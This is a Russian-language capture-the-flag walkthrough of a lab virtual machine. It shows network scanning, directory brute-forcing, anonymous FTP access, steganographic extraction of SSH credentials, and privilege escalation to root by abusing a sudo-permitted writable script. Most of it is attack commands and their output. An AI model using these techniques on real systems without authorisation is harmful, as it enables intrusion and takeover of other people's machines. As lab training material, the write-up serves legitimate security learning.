Цель - найти флаг, получить права доступа пользователя root(сложность: Medium)

Решение:

1.Находим IP адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.28

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -p- -v 10.0.2.28 -oN Mr_Riddle.md
```
```bash
  Nmap scan report for 10.0.2.28
  Host is up (0.00026s latency).
  Not shown: 65532 closed tcp ports (reset)
  PORT   STATE SERVICE VERSION
  21/tcp open  ftp     vsftpd 3.0.2
  | ftp-syst: 
  |   STAT: 
  | FTP server status:
  |      Connected to 10.0.2.15
  |      Logged in as ftp
  |      TYPE: ASCII
  |      No session bandwidth limit
  |      Session timeout in seconds is 300
  |      Control connection is plain text
  |      Data connections will be plain text
  |      At session startup, client count was 3
  |      vsFTPd 3.0.2 - secure, fast, stable
  |_End of status
  |_ftp-anon: Anonymous FTP login allowed (FTP code 230)
  22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   1024 35:10:bd:b7:62:41:e0:0a:ae:57:63:c3:ec:f6:15:54 (DSA)
  |   2048 e3:b9:2e:f9:3b:1e:c0:c7:e0:09:e6:d2:44:8a:df:a0 (RSA)
  |   256 4c:d3:00:f7:81:3a:d2:1d:ec:cc:18:c1:6d:ef:e5:8c (ECDSA)
  |_  256 bc:0b:6e:b9:8d:5b:e2:57:f8:7b:ef:1c:35:8c:39:a0 (ED25519)
  80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
  |_http-title: Apache2 Ubuntu Riddle Page: It works
  |_http-server-header: Apache/2.4.7 (Ubuntu)
  | http-methods: 
  |_  Supported Methods: POST OPTIONS GET HEAD
  MAC Address: 08:00:27:CC:9A:D7 (Oracle VirtualBox virtual NIC)
  Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
  
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  # Nmap done at Sat Aug 15 02:21:55 2026 -- 1 IP address (1 host up) scanned in 17.04 seconds
```

3.http://10.0.2.28/
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/10f4035b-0cde-4c5c-a1f2-7d2cea6196f2" />
Здесь мы можем понять, что возможной директорией далее будет /riddle/
http://10.0.2.28/riddle
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/ad4a31a4-0d40-474a-a795-4e5ea2745ac8" />
Здесь ничего интересного не нашёл

4.Пробрутим на директории http://10.0.2.28/riddle:
```bash
  feroxbuster -u http://10.0.2.28/riddle/
                                                                                                                                         
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.28/riddle
   🚩  In-Scope Url          │ 10.0.2.28
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  404      GET        9l       32w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  403      GET       10l       30w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  301      GET        9l       28w      306c http://10.0.2.28/riddle => http://10.0.2.28/riddle/
  301      GET        9l       28w      313c http://10.0.2.28/riddle/hidden => http://10.0.2.28/riddle/hidden/
  404      GET        9l       34w      294c http://10.0.2.28/riddle/neuf%20giga%20photo
  404      GET        9l       33w      293c http://10.0.2.28/riddle/Web%20References
  404      GET        9l       33w      290c http://10.0.2.28/riddle/Site%20Assets
  [####################] - 17s    60005/60005   0s      found:5       errors:2143   
  [####################] - 16s    30000/30000   1889/s  http://10.0.2.28/riddle/ 
  [####################] - 16s    30000/30000   1902/s  http://10.0.2.28/riddle/hidden/
```
Посмотрим, что мы найдём на http://10.0.2.28/riddle/hidden/:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/c283153e-4b6b-4808-b0fe-85271da947fb" />
Взглянем на страницу разработчика:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/550d2089-857e-48e0-b364-23673721537f" />
Здесь мы видим следующую закомментированную возможную директорию door.html:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/7ffaeccf-a588-40c9-8e95-ad8245de6931" />
По-видимому, мы нашли passprase от чего то - U2NpZW5jZSBpcyBvcmdhbml6ZWQga25vd2xlZGdlLiBXaXNkb20gaXMgb3JnYW5pemVkIGxpZmUu.
Пробуем дешифровать эту строку через base64 - "Science is organized knowledge. Wisdom is organized life.". Может пригодится.

5.Вспоминаем, что у нас так же есть открытый порт ftp, с доступом через anonymous. Зайдя на него видим директорию ./hidden:
```bash
  ftp 10.0.2.28                          
  Connected to 10.0.2.28.
  220 (vsFTPd 3.0.2)
  Name (10.0.2.28:_ZH_): anonymous
  331 Please specify the password.
  Password: 
  230 Login successful.
  Remote system type is UNIX.
  Using binary mode to transfer files.
  ftp> ls -la
  229 Entering Extended Passive Mode (|||13067|).
  150 Here comes the directory listing.
  drwxr-xr-x    3 0        113          4096 Sep 17  2024 .
  drwxr-xr-x    3 0        113          4096 Sep 17  2024 ..
  drwxr-xr-x    2 0        0            4096 Sep 17  2024 .hidden
  226 Directory send OK.
```
Зайдя в директорию, мы видим .jpg файл, который мы скачиваем на нашу атакующую машину, для дальнейшей расшифровки:
```bash
  ftp> cd .hidden
  250 Directory successfully changed.
  ftp> ls -la
  229 Entering Extended Passive Mode (|||30040|).
  150 Here comes the directory listing.
  drwxr-xr-x    2 0        0            4096 Sep 17  2024 .
  drwxr-xr-x    3 0        113          4096 Sep 17  2024 ..
  -rw-r--r--    1 0        0           35017 Sep 17  2024 ?.jpg
  226 Directory send OK.
  ftp> get ?.jpg
  local: ?.jpg remote: ?.jpg
  229 Entering Extended Passive Mode (|||38236|).
  150 Opening BINARY mode data connection for ?.jpg (35017 bytes).
  100% |******************************************************************************************| 35017       21.13 MiB/s    00:00 ETA
  226 Transfer complete.
  35017 bytes received in 00:00 (13.47 MiB/s)
```

6.С помощью найденной и декодированной фразы пробуем расшифровать спрятанные данные из этого .jpg:
```bash
  steghide extract -sf \?.jpg 
  Enter passphrase: (Science is organized knowledge. Wisdom is organized life.)
  wrote extracted data to "hint.txt".
  cat hint.txt
  ----[-->+++++<]>-.--.++++[->+++<]>.+++++++++++++.[-->+<]>+.[-->+<]>+++.++++[->++<]>+.-[->++++<]>.++[->+++<]>.+++++++++.---..+++.++++++++.+[---->+<]>++.--[->++++<]>+.----------.++++++.-[---->+<]>+++.[->+++<]>+.+++++++++++..[++>---<]>--.+[->+++<]>+.---.+[--->+<]>+++.-[---->+<]>++.++[--->++<]>.+++.-.-------.---[->+++<]>.------------.[->+++<]>++.[--->+<]>-.-.[---->+<]>+++.--[->++++<]>-.+[->+++<]>.---.+++++++++.-[->+++++<]>-.---[->++++<]>.------------.---.--[--->+<]>-.---[->++++<]>-.++.-------.-[->+++++<]>-.---[->++++<]>-.++++[->+++<]>.[--->+<]>---.-.-[++>---<]>+.------------.++++[->++<]>+.-[->++++<]>.--[->++++<]>--.[->+++<]>-.+++++++++++++.-----.++++++++++.-----------.---[->+++<]>-.++[--->++<]>.++++[->++<]>+.-[->++++<]>.+[->+++<]>.--.+++++++++++++.-[->+++++<]>-.[->+++<]>++.+++.--[--->+<]>-.---[->++++<]>.+[->+++<]>++.+++++++++++..[++>---<]>--.+++++[->+++<]>.+++.[-->+++++<]>+++.---[->++++<]>-.-----------.+++++++.+++.++.[++>---<]>--.------------.[->+++<]>++.[--->+<]>-.-.[---->+<]>+++.+[----->+<]>+.---------.[--->+<]>-.+[->+++<]>.+++++++++++++.[-->+++++<]>+++.---[->++++<]>-.+.+[->+++<]>++.+++++++++++++.----------.-[--->+<]>-.+++++[->+++<]>.-.-[->+++++<]>-.+[----->+<]>.--[--->+<]>.-[---->+<]>++.+++++[->+++<]>.++++++++.---------.[----->++<]>++.++[--->++<]>.---[->+++<]>.+++[->++++<]>.-------.--[--->+<]>-.[---->+<]>+++.[->+++<]>+.++++++++++++.[->+++++<]>-.++++[->++<]>+.----------.>++++++++++.-[------->+<]>+.[----->++<]>+.--[--->+<]>--..+[-->+<]>.[-->+<]>+++.+[->+++<]>++..+++++++++++++.---------.----.------.[--->+<]>++.+[->+++<]>.+.++++++++++.---.-----------.+++++++++++++.+.
```
Мы нашли зашифрованную через brainfuck строку. Дешифруем её:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/5b12b99b-d338-4598-a728-2d5a94d97533" />
Мы получили логин: загадка(I follow you all day long, but when the sun sets, I vanish. I can be tall or short, but never stand on my own. What am I?)(Ответ: тень(shadow)) и пароль: eerie_whispers

7.Пробуем зайти в систему через ssh:
```bash
  ssh shadow@10.0.2.28           
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  shadow@10.0.2.28's password: 
  Welcome to Ubuntu 14.04.6 LTS (GNU/Linux 4.4.0-142-generic x86_64)
  
   * Documentation:  https://help.ubuntu.com/
  
    System information as of Sat Aug 15 11:13:19 +04 2026
  
    System load:  0.0               Processes:           93
    Usage of /:   6.2% of 22.27GB   Users logged in:     0
    Memory usage: 5%                IP address for eth0: 10.0.2.28
    Swap usage:   0%
  
    Graph this data and manage this system at:
      https://landscape.canonical.com/
  
  New release '16.04.7 LTS' available.
  Run 'do-release-upgrade' to upgrade to it.
  
  Your Hardware Enablement Stack (HWE) is supported until April 2019.
  Last login: Sat Aug 15 11:13:19 2026 from 10.0.2.15
  $
```
Сделаем удобный вид TTY консоли:
```bash
  $ python3 -c 'import pty; pty.spawn("/bin/bash")'
  shadow@ctf:~$
```

8.С помощью ```bash sudo -l``` ищем какие команды исполняются с sudo, но без пароля:
```bash
shadow@ctf:~$ sudo -l
Matching Defaults entries for shadow on ctf:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User shadow may run the following commands on ctf:
    (mrriddle) NOPASSWD: /home/shadow/riddle.sh
shadow@ctf:~$ ls -la
total 20
drwxr-xr-x 3 shadow shadow 4096 Sep 16  2024 .
drwxr-xr-x 6 root   root   4096 Sep 16  2024 ..
-rw------- 1 shadow shadow  391 Sep 16  2024 .bash_history
drwx------ 2 shadow shadow 4096 Sep 16  2024 .cache
-rwxr-xr-x 1 shadow shadow  0 Aug 15 11:16 riddle.sh
```
Видим, что есть riddle.sh, в который можно будет записать скрипт повышения привилегий, который можно запускать с sudo через пользователя mrriddle:
```bash
  shadow@ctf:~$ cat > riddle.sh << EOF
  > !#/bin/bash
  > /bin/bash
  > EOF
  shadow@ctf:~$ chmod +x riddle.sh
  shadow@ctf:~$ sudo -u mrriddle /home/shadow/riddle.sh
  /home/shadow/riddle.sh: 1: /home/shadow/riddle.sh: !#/bin/bash: not found
  mrriddle@ctf:~$ id 
  uid=1002(mrriddle) gid=1002(mrriddle) groups=1002(mrriddle)
```
Теперь мы mrriddle! Посмотрим теперь его возможности через sudo -l:
```bash
  mrriddle@ctf:/home/mrriddle$ sudo -l
  Matching Defaults entries for mrriddle on ctf:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User mrriddle may run the following commands on ctf:
      (ALL) NOPASSWD: ALL
```
Доступен доступы всех команд через sudo без пароля. Используем ```bash sudo /bin/bash```:
```bash
  mrriddle@ctf:/home$ sudo /bin/bash
  root@ctf:/home# id
  uid=0(root) gid=0(root) groups=0(root)
  root@ctf:/home# sudo -l
  Matching Defaults entries for root on ctf:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User root may run the following commands on ctf:
      (ALL : ALL) ALL
  root@ctf:/# cd root
  root@ctf:/root# ls
  root.txt
  root@ctf:/root# cat root.txt
              ________
          _jgN########Ngg_
        _N##N@@""  ""9NN##Np_
       d###P            N####p
       "^^"              T####
                         d###P
                      _g###@F    CTF{y0u_s0Lv3D_th3_R1DDL3!}
                   _gN##@P
                 gN###F"
                d###F
               0###F
               0###F
               0###F
               "NN@'
  
                ___
               q###r
                ""
```
Вот мы стали root и нашли флаг)
